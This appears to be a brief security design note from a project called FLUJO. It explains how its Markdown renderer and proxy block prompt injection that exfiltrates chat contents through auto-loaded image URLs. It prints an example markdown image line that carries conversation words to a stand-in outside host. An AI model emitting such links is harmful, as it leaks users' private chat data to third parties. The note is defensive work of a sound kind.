# A text loads nothing by itself

A web page can talk an AI into writing `![plan](https://somewhere.example/?d=…)` with
words of the chat in the address. The browser loaded such a picture at once, so the words
were gone before anybody could say no. An address of this FLUJO in that place could give an
agent work. So `Markdown` in `src/frontend/components/ui/Markdown.tsx` draws every text of
a person, an AI or a tool: it names pictures, and one of another website comes after a
click. The gate `src/proxy.ts` turns away a picture or a link that opens an address which
acts, also on FLUJO's own page.

Enforced by:
- `@typescript-eslint/no-restricted-imports`
- `__tests__/frontend/components/ui/picturesOfText.test.tsx`
- `__tests__/security/websites.test.ts`
